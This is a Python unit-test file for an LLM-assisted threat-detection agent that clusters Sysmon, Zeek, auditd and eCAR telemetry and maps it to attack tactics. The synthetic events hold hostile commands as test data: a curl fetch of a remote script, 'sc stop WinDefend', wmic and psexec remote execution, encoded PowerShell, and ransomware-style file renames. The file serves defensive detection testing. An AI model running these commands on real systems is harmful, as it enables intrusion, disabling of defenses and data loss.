from __future__ import annotations

import unittest
from pathlib import Path
from typing import Any

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import (
    build_precision_refiner_messages,
    build_ta_specialist_messages,
)
from submission_agent.detectors.sequence_detectors import (
    LotlDiscoveryBurstDetector,
    RansomwareFileBurstDetector,
)
from submission_agent.detectors.ta_semantics import build_semantic_ta_pool
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.env.baseline import CrossScenarioBaseline, source_family
from submission_agent.env.cluster_builder import _bridge_process_injections
from submission_agent.env.cluster_ranking import dedupe_and_rank_clusters
from submission_agent.env.graph_builder import EntityCluster, ProcessNode, ScenarioEntityGraph
from submission_agent.env.models import DisjointSet
from submission_agent.env.templates import build_template_key, hash_template
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import OpenAICompatClient
from submission_agent.llm.router import StructuredCallResult
from submission_agent.orchestration.nodes.adjudicate import _run_precision_refiner
from submission_agent.orchestration.nodes.build_env import _select_initial_clusters_and_strong
from submission_agent.orchestration.nodes.challenge import _detect_challenge_trigger, challenge_node
from submission_agent.orchestration.nodes.investigate import _record_baseline_outputs
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
)
from submission_agent.orchestration.ta_calibrator import aggregate_voted_tactics
from submission_agent.parsers.ecar import parse_ecar_record
from submission_agent.parsers.windows_xml import parse_windows_xml_record
from submission_agent.parsers.zeek import parse_zeek_record
from submission_agent.schema import CandidateHit, IndexedRef, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox


def _ev(
    pid: str,
    *,
    host: str = "wks-01",
    source_type: str = "sysmon",
    event_type: str = "Sysmon:1",
    action: str = "1",
    ts: float = 1_700_000_000.0,
    image_path: str = "",
    parent_image: str = "",
    command_line: str = "",
    target_path: str = "",
    src_ip: str = "",
    dst_ip: str = "",
    dst_port: str = "",
    domain: str = "",
    user: str = "alice",
    proc_pid: str = "",
    ppid: str = "",
    summary: str = "",
    extra: dict[str, Any] | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        physical_id=pid,
        filepath=f"{host}/log",
        linenumber=1,
        source_type=source_type,
        timestamp=ts,
        host=host,
        event_type=event_type,
        action=action,
        user=user,
        pid=proc_pid,
        ppid=ppid,
        image_path=image_path,
        parent_image=parent_image,
        command_line=command_line,
        target_path=target_path,
        src_ip=src_ip,
        dst_ip=dst_ip,
        dst_port=dst_port,
        domain=domain,
        summary=summary or command_line or target_path or event_type,
        extra=dict(extra or {}),
    )


def _make_state(graph: ScenarioEntityGraph, *, router: Any = None, budget_cny: float = 1.0) -> InvestigationState:
    cfg = PipelineConfig.load(profile="default")
    env = RuntimeEnv(
        data_path=Path("."),
        answer_path=Path("."),
        openai_api_key="k",
        openai_base_url="http://localhost",
        openai_models=["deepseek-v4.1-flash", "glm-5.3", "hy4"],
    )
    budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=3600.0)
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("."),
        data_dir=Path("."),
        config=cfg,
        runtime_env=env,
        budget=budget,
        llm_client=None,
        scenario_budget_cny=budget_cny,
    )
    basket = EvidenceBasket(graph)
    toolbox = ForensicToolbox(graph, basket)
    st = InvestigationState(
        ctx=ctx,
        can_use_llm=router is not None,
        graph=graph,
        basket=basket,
        toolbox=toolbox,
        router=router,
        rem_budget=budget_cny,
    )
    basket.register_visible_clusters([c.cluster_id for c in graph.clusters], is_initial=True)
    return st


class TestV17Features(unittest.TestCase):
    def test_version_and_challenge_threshold_and_confirmed_clusters(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v17")
        graph = ScenarioEntityGraph("v17-chal")
        e1 = _ev("p1", event_type="zeek:conn", source_type="zeek_conn", dst_ip="198.51.100.9", dst_port="443")
        e2 = _ev("p2", event_type="Sysmon:1", image_path="C:\\Windows\\System32\\ping.exe", command_line="ping 127.0.0.1")
        graph.events = {"p1": e1, "p2": e2}
        c1 = EntityCluster(
            cluster_id="C001",
            event_ids=["p1"],
            core_witness_ids=["p1"],
            hosts=["wks-01"],
            modalities=["zeek_conn"],
            start_ts=1_700_000_000.0,
            end_ts=1_700_000_010.0,
            score=2.0,
            max_rule_score=0.84,
        )
        c2 = EntityCluster(
            cluster_id="C002",
            event_ids=["p2"],
            core_witness_ids=["p2"],
            hosts=["wks-01"],
            modalities=["sysmon"],
            start_ts=1_700_000_000.0,
            end_ts=1_700_000_010.0,
            score=1.0,
            max_rule_score=0.0,
        )
        graph.clusters = [c1, c2]
        graph.cluster_by_id = {"C001": c1, "C002": c2}

        class _ChalRouter:
            def pick_diverse_panel(self, *_args: Any, **_kwargs: Any) -> list[str]:
                return ["glm-5.3"]

            def call_structured(self, *_args: Any, **_kwargs: Any) -> StructuredCallResult:
                return StructuredCallResult(
                    ok=True,
                    data={
                        "verdict": "attack",
                        "confirmed_clusters": ["C001"],
                        "exclude_event_aliases": [],
                        "objections": ["C002 is routine ping"],
                    },
                    model="glm-5.3",
                )

        st = _make_state(graph, router=_ChalRouter())
        st.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c1, c2], attack_summary="test")
        self.assertIn("zero_strong_rule_attack", _detect_challenge_trigger(st))
        challenge_node(st)
        self.assertTrue(st.challenge.ran)
        self.assertEqual(st.challenge.confirmed_cluster_ids, ["C001"])
        self.assertEqual(st.challenge.dropped_cluster_ids, ["C002"])
        self.assertIn("uncorroborated_bystander_clusters=['C002']", st.challenge.summary)

    def test_multiline_baseline_ledger_and_is_compact_decoupled(self) -> None:
        graph = ScenarioEntityGraph("v17-ledger")
        evs = [_ev(f"p{i}", ts=1_700_000_000.0 + i) for i in range(150)]
        graph.events = {e.physical_id: e for e in evs}
        c1 = EntityCluster(
            cluster_id="C001",
            event_ids=[e.physical_id for e in evs],
            core_witness_ids=[e.physical_id for e in evs],
            hosts=["wks-01"],
            modalities=["sysmon"],
            start_ts=1_700_000_000.0,
            end_ts=1_700_000_200.0,
            score=3.0,
            max_rule_score=0.90,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}

        is_compact, _, _ = _select_initial_clusters_and_strong(graph, max_clusters=75, max_events=120)
        self.assertFalse(is_compact)

        st = _make_state(graph)
        tool_out = (
            "get_entity_baseline(dst_ip=198.51.100.7): matched 12 events\n"
            "  cadence=PERIODIC_BG (median_gap=300.0s, cv=0.05)\n"
            "  hosts=['wks-01', 'wks-02'] users=['svc_backup']\n"
            "  cross_scenario_df=8\n"
        )
        _record_baseline_outputs(st, tool_out)
        rendered = st.ledger.render_compact_summary()
        self.assertIn("PERIODIC_BG", rendered)
        self.assertIn("cross_scenario_df=8", rendered)

    def test_ta_prefix_cache_alignment_with_findings(self) -> None:
        graph = ScenarioEntityGraph("v17-cache")
        e1 = _ev("p1", command_line="powershell -enc AAAA", image_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
        graph.events = {"p1": e1}
        c1 = EntityCluster(
            cluster_id="C001",
            event_ids=["p1"],
            core_witness_ids=["p1"],
            hosts=["wks-01"],
            start_ts=1_700_000_000.0,
            end_ts=1_700_000_010.0,
            score=3.0,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}
        basket = EvidenceBasket(graph)
        msgs_no = build_ta_specialist_messages(
            graph=graph,
            basket=basket,
            confirmed_ids=["p1"],
            attack_summary="Encoded execution",
            draft_tactics=[{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1"]}],
            pid_to_clusters={"p1": ["C001"]},
            ledger_summary="H1: encoded powershell on wks-01",
            include_draft=False,
        )
        msgs_yes = build_ta_specialist_messages(
            graph=graph,
            basket=basket,
            confirmed_ids=["p1"],
            attack_summary="Encoded execution",
            draft_tactics=[{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1"]}],
            pid_to_clusters={"p1": ["C001"]},
            ledger_summary="H1: encoded powershell on wks-01",
            include_draft=True,
        )
        marker = "</TELEMETRY_DATA>"
        prefix_no = msgs_no[1]["content"].split(marker)[0] + marker
        prefix_yes = msgs_yes[1]["content"].split(marker)[0] + marker
        self.assertEqual(prefix_no, prefix_yes)
        self.assertIn("<INVESTIGATION_FINDINGS>", prefix_no)
        self.assertIn("Draft tactics from investigation", msgs_yes[1]["content"].split(marker)[1])

    def test_client_timeout_cooling_and_complexity_budget(self) -> None:
        budget = BudgetTracker(max_budget_cny=20.0, total_time_limit_seconds=3300.0)
        client = OpenAICompatClient(base_url="http://localhost", api_key="k", budget=budget)
        self.assertFalse(client.is_provider_cooling("glm-5.3-flash"))
        client._record_timeout_for_cooling("glm-5.3-flash", sse_empty_guard=True)
        self.assertTrue(client.is_provider_cooling("glm-5.3-flash"))
        client._record_timeout_for_cooling("deepseek-v4.1-flash", sse_empty_guard=False)
        self.assertFalse(client.is_provider_cooling("deepseek-v4.1-flash"))
        client._record_timeout_for_cooling("deepseek-v4.1-flash", sse_empty_guard=False)
        self.assertTrue(client.is_provider_cooling("deepseek-v4.1-flash"))
        client._reset_timeout_streak("deepseek-v4.1-flash")

        low_alloc = budget.allocate_scenario_budget(21, complexity_weight=0.45, scenario_workers=3)
        std_alloc = budget.allocate_scenario_budget(21, complexity_weight=1.0, scenario_workers=3)
        high_alloc = budget.allocate_scenario_budget(21, complexity_weight=1.25, scenario_workers=3)
        self.assertLess(low_alloc, std_alloc)
        self.assertGreater(high_alloc, std_alloc)

        from submission_agent.llm.client import extract_json_object

        ref_parsed = extract_json_object('{"exclude_group_ids": ["G1"], "reason": "routine ping"}')
        self.assertIsNotNone(ref_parsed)
        assert ref_parsed is not None
        self.assertEqual(ref_parsed["exclude_group_ids"], ["G1"])

        win_path_parsed = extract_json_object(
            r'{"action": "query", "calls": [{"tool": "search_indicator", "args": {"indicator": "C:\Users\Public\drop.exe"}}]}'
        )
        self.assertIsNotNone(win_path_parsed)
        assert win_path_parsed is not None
        self.assertEqual(win_path_parsed["action"], "query")

    def test_anti_self_suppression_baseline_and_family_split(self) -> None:
        self.assertEqual(source_family("auditd"), "auditd")
        self.assertEqual(source_family("syslog"), "syslog")
        self.assertEqual(source_family("ids_alert"), "ids_alert")

        img_h = hash_template("img:c:/users/<u>/appdata/local/temp/tool.exe")
        tpl_h = hash_template("ps_cradle_burst")
        bl = CrossScenarioBaseline(
            num_online_scenarios=21,
            num_prior_scenarios=3,
            prior_df={tpl_h: 1},
            online_df={tpl_h: 4},
            online_total={tpl_h: 6},
            online_image_df={img_h: 4},
            per_scenario_counts={"sc-01": {tpl_h: 1}},
            per_scenario_images={"sc-01": {img_h}},
            per_scenario_image_counts={"sc-01": {img_h: 2}},
            modality_online_df={"sysmon": 21},
            per_scenario_modalities={"sc-01": {"sysmon"}},
        )
        self.assertTrue(bl.is_novel_image("sc-01", img_h, source_family="sysmon", local_count=2))
        self.assertFalse(bl.should_suppress_rule("sc-01", tpl_h, source_family="sysmon"))
        self.assertFalse(bl.is_strong_background("sc-01", tpl_h, source_family="sysmon"))

        x1 = _ev(
            "x1",
            source_type="zeek_x509",
            event_type="zeek:x509",
            extra={"certificate.subject": "CN=198.51.100.10", "certificate.issuer": "CN=198.51.100.10"},
        )
        x2 = _ev(
            "x2",
            source_type="zeek_x509",
            event_type="zeek:x509",
            extra={"certificate.subject": "CN=203.0.113.20", "certificate.issuer": "CN=203.0.113.20"},
        )
        self.assertNotEqual(build_template_key(x1), build_template_key(x2))

    def test_c2_beacon_exempt_from_periodic_bg_and_injection_dsu(self) -> None:
        graph = ScenarioEntityGraph("v17-c2-inj")
        cands: list[EntityCluster] = []
        for idx in range(5):
            pid = f"c2-{idx}"
            ev = _ev(
                pid,
                source_type="zeek_conn",
                event_type="zeek:conn",
                ts=1_700_000_000.0 + idx * 60.0,
                dst_ip="198.51.100.88",
                dst_port="443",
            )
            graph.events[pid] = ev
            cands.append(
                EntityCluster(
                    cluster_id=f"C{idx + 1:03d}",
                    event_ids=[pid],
                    core_witness_ids=[pid],
                    hosts=["wks-01"],
                    modalities=["zeek_conn"],
                    start_ts=ev.timestamp,
                    end_ts=ev.timestamp,
                    score=3.0,
                    max_rule_score=0.80,
                    ext_ips=["198.51.100.88"],
                    has_bare_ip_tls=True,
                    card_summary=f"[C{idx + 1:03d}] beacon",
                )
            )
        graph.ext_ip_total_hits["198.51.100.88"] = 5
        ranked = dedupe_and_rank_clusters(graph, cands)
        self.assertTrue(all(c.cadence_tag != "PERIODIC_BG" for c in ranked))

        p_src = ProcessNode(
            key="wks-01:src",
            host="wks-01",
            image="C:\\Users\\alice\\Downloads\\loader.exe",
            has_novel_image=True,
        )
        p_tgt = ProcessNode(
            key="wks-01:tgt",
            host="wks-01",
            image="C:\\Windows\\System32\\notepad.exe",
        )
        p_cont = ProcessNode(
            key="wks-01:cont",
            host="wks-01",
            image="C:\\Windows\\System32\\svchost.exe",
        )
        graph.procs = {"wks-01:src": p_src, "wks-01:tgt": p_tgt, "wks-01:cont": p_cont}
        graph.proc_injection_edges = [
            ("wks-01:src", "wks-01:tgt", "Sysmon:8"),
            ("wks-01:src", "wks-01:cont", "Sysmon:8"),
        ]
        seeds = {"wks-01:src"}
        dsu = DisjointSet()
        _bridge_process_injections(graph, seeds, dsu)
        self.assertIn("wks-01:tgt", seeds)
        self.assertEqual(dsu.find("P:wks-01:src"), dsu.find("P:wks-01:tgt"))
        self.assertNotIn("wks-01:cont", seeds)

    def test_auditd_flow_and_parser_field_enrichment(self) -> None:
        graph = ScenarioEntityGraph("v17-aud")
        a1 = _ev(
            "a1",
            host="lnx-01",
            source_type="auditd",
            event_type="auditd:EXECVE",
            ts=100.0,
            proc_pid="4200",
            image_path="/usr/bin/curl",
            command_line="curl http://198.51.100.5/p.sh",
            extra={"audit_type": "EXECVE", "audit_seq": "10"},
        )
        a2 = _ev(
            "a2",
            host="lnx-01",
            source_type="auditd",
            event_type="auditd:SOCKADDR",
            ts=105.0,
            proc_pid="4200",
            dst_ip="198.51.100.5",
            dst_port="80",
            extra={"audit_type": "SOCKADDR", "audit_seq": "11"},
        )
        graph.events = {"a1": a1, "a2": a2}
        graph._attach_auditd_events([a1, a2])
        self.assertEqual(len(graph.procs), 1)
        node = next(iter(graph.procs.values()))
        self.assertEqual([fe.physical_id for fe in node.flow_events], ["a2"])

        xml_ref = IndexedRef("x1", "wks-01/windows_event_sysmon.xml", 1)
        xml_line = (
            "<Event><System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>17</EventID>"
            "<Computer>WKS-01</Computer><TimeCreated SystemTime='2025-01-01T00:00:00Z'/></System>"
            "<EventData><Data Name='PipeName'>\\msagent_99</Data><Data Name='ParentCommandLine'>cmd.exe</Data></EventData></Event>"
        )
        ev_xml = parse_windows_xml_record(xml_ref, {"raw_text": xml_line})
        self.assertEqual(ev_xml.extra.get("PipeName"), "\\msagent_99")
        self.assertEqual(ev_xml.command_line, "")

        z_ref = IndexedRef("z1", "sensor/http.json", 1)
        ev_z = parse_zeek_record(z_ref, {"ts": 100.0, "orig_fuids": ["F1"], "hostname": "WKS-01"}, zeek_stream="http")
        self.assertEqual(ev_z.extra.get("orig_fuids"), ["F1"])
        self.assertEqual(ev_z.extra.get("hostname"), "WKS-01")

        ec_ref = IndexedRef("ec1", "wks-01/ecar.json", 1)
        ev_ec = parse_ecar_record(
            ec_ref,
            {
                "object": "FILE",
                "action": "RENAME",
                "properties": {"original_file_name": "cmd.exe", "bytes_sent": 4096, "new_file_path": "/data/a.locked"},
            },
        )
        self.assertEqual(ev_ec.extra.get("original_file_name"), "cmd.exe")
        self.assertEqual(ev_ec.extra.get("bytes_sent"), 4096)
        self.assertEqual(ev_ec.extra.get("new_file_path"), "/data/a.locked")

    def test_new_universal_and_sequence_detectors(self) -> None:
        h_impair = evaluate_universal_rules(_ev("i1", command_line="sc stop WinDefend"))
        self.assertTrue(any(h.rule_id == "IMPAIR_DEFENSES_OR_LOGGING" and "TA0112" in h.tactics for h in h_impair))
        h_lat = evaluate_universal_rules(_ev("l1", command_line="wmic /node:10.0.0.8 process call create cmd.exe"))
        self.assertTrue(any(h.rule_id == "LATERAL_REMOTE_EXEC" and "TA0008" in h.tactics for h in h_lat))
        h_post = evaluate_universal_rules(
            _ev(
                "ex1",
                source_type="zeek_http",
                event_type="zeek:http",
                action="POST",
                dst_ip="198.51.100.44",
                dst_port="443",
                extra={"request_body_len": 250000},
            )
        )
        self.assertTrue(any(h.rule_id == "EXFIL_HTTP_POST_UPLOAD" and "TA0010" in h.tactics for h in h_post))
        h_pipe = evaluate_universal_rules(_ev("np1", event_type="Sysmon:17", extra={"PipeName": "\\msagent_1234"}))
        self.assertTrue(any(h.rule_id == "C2_SUSPICIOUS_NAMED_PIPE" for h in h_pipe))
        h_ids = evaluate_universal_rules(
            _ev("id1", source_type="ids_alert", event_type="ids_alert", summary="Cobalt Strike C2 beacon", extra={"priority": 1})
        )
        self.assertTrue(any(h.rule_id == "IDS_HIGH_SEVERITY_ALERT" and "TA0011" in h.tactics for h in h_ids))

        disc = LotlDiscoveryBurstDetector()
        disc_evs = [
            _ev("d1", ts=10.0, ppid="500", command_line="whoami"),
            _ev("d2", ts=20.0, ppid="500", command_line="ipconfig /all"),
            _ev("d3", ts=30.0, ppid="500", command_line="netstat -ano"),
            _ev("d4", ts=40.0, ppid="500", command_line="tasklist /v"),
        ]
        for e in disc_evs:
            disc.observe(e)
        d_hits = disc.finalize({e.physical_id for e in disc_evs}, novel_pids={"d1"})
        self.assertEqual(len(d_hits), 4)
        self.assertTrue(all(h.rule_id == "DISCOVERY_LOTL_BURST" for h in d_hits))

        ransom = RansomwareFileBurstDetector()
        r_evs = [
            _ev("r" + str(i), ts=100.0 + i, event_type="eCAR:FILE:RENAME", proc_pid="777", image_path="/tmp/enc", target_path=f"/data/f{i}.locked")
            for i in range(8)
        ]
        for e in r_evs:
            ransom.observe(e)
        r_hits = ransom.finalize({e.physical_id for e in r_evs})
        self.assertTrue(any(h.rule_id == "IMPACT_RANSOMWARE_BURST" for h in r_hits))

    def test_precision_refiner_skips_clean_and_prunes_noisy_bystanders(self) -> None:
        graph = ScenarioEntityGraph("v17-ref")
        atk_node = ProcessNode(
            key="wks-01:atk",
            host="wks-01",
            image="C:\\Users\\alice\\Downloads\\evil.exe",
            has_novel_image=True,
            create_ids=["a_create"],
            term_ids=["a_term"],
        )
        bys_node = ProcessNode(
            key="wks-01:bys",
            host="wks-01",
            image="C:\\Windows\\System32\\timeout.exe",
        )
        all_ids: list[str] = ["a_create", "a_term"]
        graph.events["a_create"] = _ev("a_create", ts=10.0, image_path=atk_node.image, command_line="evil.exe -run")
        graph.events["a_term"] = _ev("a_term", ts=20.0, event_type="Sysmon:5", image_path=atk_node.image)
        graph.rule_hits_by_id["a_create"] = [CandidateHit("a_create", "u", "EXEC_PS_ENCODED", 0.94, ("TA0002",), "test")]
        for i in range(40):
            pid = f"b_{i}"
            all_ids.append(pid)
            graph.events[pid] = _ev(pid, ts=30.0 + i, image_path=bys_node.image, command_line="timeout /t 5")
            bys_node.action_ids.append(pid)
        graph.procs = {"wks-01:atk": atk_node, "wks-01:bys": bys_node}
        c1 = EntityCluster(
            cluster_id="C001",
            event_ids=list(all_ids),
            core_witness_ids=list(all_ids),
            hosts=["wks-01"],
            process_keys=["wks-01:atk", "wks-01:bys"],
            start_ts=10.0,
            end_ts=70.0,
            score=4.0,
            max_rule_score=0.94,
            has_novel_image=True,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}

        class _RefRouter:
            def pick_model(self, *_args: Any, **_kwargs: Any) -> str:
                return "deepseek-v4.1-flash"

            def call_structured(self, *_args: Any, **_kwargs: Any) -> StructuredCallResult:
                return StructuredCallResult(
                    ok=True,
                    data={"exclude_group_ids": ["G1"], "reason": "routine timeout bystander"},
                    model="deepseek-v4.1-flash",
                )

        st = _make_state(graph, router=_RefRouter())
        st.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c1], attack_summary="evil run")
        for pid in ["a_create", "a_term"]:
            st.toolbox.pid_to_proc_key[pid] = "wks-01:atk"
            st.toolbox.pid_to_clusters[pid] = ["C001"]
        for i in range(40):
            st.toolbox.pid_to_proc_key[f"b_{i}"] = "wks-01:bys"
            st.toolbox.pid_to_clusters[f"b_{i}"] = ["C001"]

        msgs, gmap = build_precision_refiner_messages(
            graph=graph,
            basket=st.basket,
            confirmed_clusters=[c1],
            all_confirmed_ids=all_ids,
            locked_pids={"a_create", "a_term"},
            pid_to_clusters=st.toolbox.pid_to_clusters,
            pid_to_proc_key=st.toolbox.pid_to_proc_key,
        )
        self.assertTrue(msgs)
        self.assertIn("G1", gmap)
        self.assertEqual(len(gmap["G1"]), 40)

        refined, dropped, meta = _run_precision_refiner(st, [c1], all_ids, {"a_create", "a_term"})
        self.assertEqual(len(dropped), 0)
        self.assertEqual(meta.get("precision_refiner"), "aborted_overprune")

        graph.events["a_act"] = _ev("a_act", ts=15.0, event_type="Sysmon:11", image_path=atk_node.image, target_path="C:\\temp\\drop.dll")
        graph.rule_hits_by_id["a_act"] = [CandidateHit("a_act", "u", "EVASION_SYSTEM_BIN_WRITE", 0.88, ("TA0005",), "drop")]
        st.toolbox.pid_to_proc_key["a_act"] = "wks-01:atk"
        st.toolbox.pid_to_clusters["a_act"] = ["C001"]
        all_ids_3 = ["a_create", "a_act", "a_term"] + [f"b_{i}" for i in range(40)]
        refined2, dropped2, meta2 = _run_precision_refiner(st, [c1], all_ids_3, {"a_create", "a_term"})
        self.assertEqual(len(dropped2), 40)
        self.assertEqual(refined2, ["a_create", "a_act", "a_term"])
        self.assertIn("dropped_40", str(meta2.get("precision_refiner")))

        clean_ref, clean_drop, clean_meta = _run_precision_refiner(st, [c1], ["a_create", "a_act", "a_term"], {"a_create", "a_term"})
        self.assertEqual(clean_ref, ["a_create", "a_act", "a_term"])
        self.assertEqual(clean_drop, set())
        self.assertEqual(clean_meta, {})

    def test_ta_v2_semantics_and_anchor_first_top3(self) -> None:
        e_gac = _ev("g1", event_type="Sysmon:7", target_path="C:\\Windows\\Microsoft.NET\\Framework64\\v4.0\\clr.dll")
        e_side = _ev("s1", event_type="Sysmon:7", target_path="C:\\Users\\alice\\Downloads\\WindowsCodecs.dll")
        e_apt = _ev("apt1", event_type="eCAR:FLOW:CONNECT", image_path="/usr/bin/apt-get", dst_ip="198.51.100.2")
        e_pipe = _ev("pipe1", event_type="Sysmon:17", extra={"PipeName": "\\msagent_55"})
        pool = build_semantic_ta_pool(
            ["g1", "s1", "apt1", "pipe1"],
            events_by_id={"g1": e_gac, "s1": e_side, "apt1": e_apt, "pipe1": e_pipe},
            rule_hits_by_id={},
        )
        self.assertNotIn("g1", pool.get("TA0005", []))
        self.assertIn("s1", pool.get("TA0005", []))
        self.assertNotIn("apt1", pool.get("TA0011", []))
        self.assertIn("pipe1", pool.get("TA0011", []))

        e_noise = _ev("n1", event_type="Sysmon:10", ts=10.0)
        e_gold = _ev("gold1", event_type="Sysmon:1", ts=11.0, command_line="psexec \\\\srv-01 cmd")
        hits = {"gold1": [CandidateHit("gold1", "u", "LATERAL_REMOTE_EXEC", 0.90, ("TA0008", "TA0002"), "psexec")]}
        samples = [
            [{"ta": "TA0008", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
            [{"ta": "TA0008", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
            [{"ta": "TA0008", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
        ]
        ta_map = aggregate_voted_tactics(
            samples,
            alias_to_pid={"E1": "n1", "E2": "gold1"},
            confirmed_ids=["n1", "gold1"],
            events_by_id={"n1": e_noise, "gold1": e_gold},
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertEqual(ta_map["TA0008"][0], "gold1")


if __name__ == "__main__":
    unittest.main()
